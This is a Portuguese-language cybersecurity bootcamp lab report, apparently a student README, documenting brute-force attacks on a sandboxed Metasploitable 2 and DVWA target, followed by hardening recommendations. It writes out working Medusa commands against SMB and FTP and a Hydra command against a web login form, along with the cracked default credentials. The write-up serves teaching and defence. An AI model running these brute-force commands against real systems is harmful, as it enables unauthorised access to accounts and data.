# 🛡️ Relatório Técnico: Auditoria de Segurança e Hardening de Infraestrutura

![Status](https://img.shields.io/badge/Status-Concluído-success?style=for-the-badge)
![Security](https://img.shields.io/badge/Security-Red%20Team-red?style=for-the-badge)
![Platform](https://img.shields.io/badge/OS-Kali%20Linux-blue?style=for-the-badge)
![Tools](https://img.shields.io/badge/Tools-Medusa%20|%20Hydra%20|%20Nmap-orange?style=for-the-badge)

> **Contexto:** Bootcamp de Cibersegurança - DIO
> **Escopo:** Simulação de Ataques de Força Bruta (*Brute Force*) e Defesa em Profundidade.

---

## 📑 Sumário Executivo

Este relatório documenta a execução de um **Pentest (Teste de Intrusão)** em ambiente controlado (*Sandbox*). O objetivo foi explorar vulnerabilidades de autenticação em protocolos legados (SMB, FTP) e aplicações web, utilizando técnicas de **Credential Stuffing** e **Dictionary Attacks**, culminando na elaboração de diretrizes de mitigação baseadas nas melhores práticas da indústria (CIS Benchmarks).

---

## 🏗️ Arquitetura do Laboratório

O ambiente foi isolado utilizando uma rede *Host-Only* para garantir a conformidade ética e a segurança dos testes, impedindo vazamento de tráfego malicioso.

| Ativo | Sistema Operacional | IP | Função/Serviços |
| :--- | :--- | :--- | :--- |
| **Atacante (Red Team)** | Kali Linux 2024.x | `172.16.33.62` | Orquestração de Ataques |
| **Alvo (Target)** | Metasploitable 2 | `192.168.20.10` | Servidor Vulnerável (vsftpd, Samba, Apache) |

---

## ⚔️ Fase 1: Inteligência e Preparação (Wordlists)

Diferente de ataques amadores, este engajamento utilizou wordlists profissionais nativas do Kali Linux. A lista escolhida foi a **RockYou**, que contém mais de 14 milhões de senhas reais vazadas em incidentes de segurança.

**Procedimento de Preparação do Arsenal:**

## 1. Localizando e descompactando a wordlist 'rockyou' (padrão do Kali)

Localização original: /usr/share/wordlists/rockyou.txt.gz

```bash
cp /usr/share/wordlists/rockyou.txt.gz .
gunzip rockyou.txt.gz
```

## 2. Otimização para o Lab (Criando uma Target List)

## Para fins de demonstração (PoC), filtramos apenas as top 1000 senhas ou padrões específicos

```bash
head -n 1000 rockyou.txt > top1000_pass.txt
```

* **Nota Técnica:** Em um cenário real de Black Box, utilizaríamos a lista completa ou ferramentas como Cewl para gerar dicionários baseados no conteúdo do site alvo.

### ⚔️ Fase 2: Exploração e Ataque (Red Team)

#### 2.1. Ataque ao Protocolo SMB (Porta 445)

* **Vetor:** Tentativa de acesso não autorizado a compartilhamentos de arquivos corporativos via força bruta.

* **Ferramenta:** Medusa (Módulo smbnt)

* **Comando Executado:**

```Bash
medusa -h 192.168.20.10 -U users.txt -P top1000_pass.txt -M smbnt -f
```

### Evidência de Comprometimento:

✅ ACCOUNT FOUND: [smbnt] Host: 192.168.20.10 User: admin Password: admin

Impacto: Acesso total à leitura e escrita de documentos confidenciais na rede interna.
(Validação via smbclient -L //192.168.20.10 -U admin)

#### 2.2. Ataque ao Protocolo FTP (Porta 21)

* **Vetor:** Interceptação de credenciais em texto claro (Cleartext) e senhas fracas.

* **Ferramenta:** Medusa (Módulo ftp)

* **Comando Executado:**

```Bash
medusa -h 192.168.20.10 -U users.txt -P top1000_pass.txt -M ftp -f
```

### Evidência de Comprometimento

✅ ACCOUNT FOUND: [ftp] Host: 192.168.20.10 User: msfadmin Password: msfadmin

Impacto: Exfiltração de dados e possibilidade de upload de webshells para controle remoto do servidor.

#### 2.3. Ataque à Aplicação Web (DVWA - Porta 80)

* **Vetor:** Quebra de autenticação em formulário HTML via método POST.

* **Ferramenta:** Hydra (Selecionada pela robustez em lidar com HTTP/Cookies).

* **Comando Executado:**

```Bash
hydra -l admin -P top1000_pass.txt 192.168.20.10 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

Análise Técnica:

http-post-form: Define o vetor de ataque.

Login failed: String de parada (indica erro ao Hydra).

#### Evidência de Comprometimento

✅ 1 valid password found > [80][http-post-form] host: 192.168.20.10 login: admin password: password

### 🛡️ Fase 3: Relatório de Mitigação (Blue Team)

A análise pós-exploração identificou falhas críticas de configuração. Abaixo estão as recomendações para Hardening:

### 🔒 Gestão de Identidade e Acesso (IAM)

[ ] Política de Senhas (NIST 800-63B): Banir senhas comuns (como as encontradas na RockYou) e exigir entropia mínima.

[ ] Account Lockout: Implementar bloqueio temporário após 5 tentativas falhas para neutralizar força bruta.

[ ] MFA (Múltiplo Fator): Implementar 2FA obrigatório, tornando a descoberta da senha insuficiente para o acesso.

🌐 Segurança de Rede e Serviços
[ ] Descontinuação de Protocolos Inseguros: Substituir FTP por SFTP (SSH) e Telnet por SSH.

[ ] Segmentação de Rede: Restringir acesso SMB apenas a VLANs administrativas via Firewall/ACLs.

[ ] Monitoramento (SIEM): Configurar regras no Fail2Ban ou Wazuh para detectar e banir IPs com comportamento de Password Spraying.

### 📚 Conclusão

A auditoria demonstrou que a utilização de credenciais padrão (default credentials) representa um risco crítico à integridade da infraestrutura. A facilidade com que ferramentas automatizadas (Medusa/Hydra) comprometeram os serviços reforça a necessidade de uma postura de segurança proativa, focada em monitoramento contínuo e defesa em profundidade.

Aviso Legal: Este projeto foi realizado exclusivamente para fins educacionais em ambiente controlado.

Desenvolvido por Cristiano
